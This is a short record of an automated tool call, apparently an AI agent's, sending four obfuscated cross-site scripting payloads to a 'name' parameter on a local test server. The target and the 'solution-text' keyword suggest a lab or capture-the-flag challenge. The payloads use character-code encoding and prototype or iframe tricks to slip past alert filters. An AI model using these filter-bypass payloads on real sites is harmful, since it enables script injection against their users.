# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))","var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))","window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))","Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))"]}},"identifier":"xss_prototype_alert_bypass"}
```

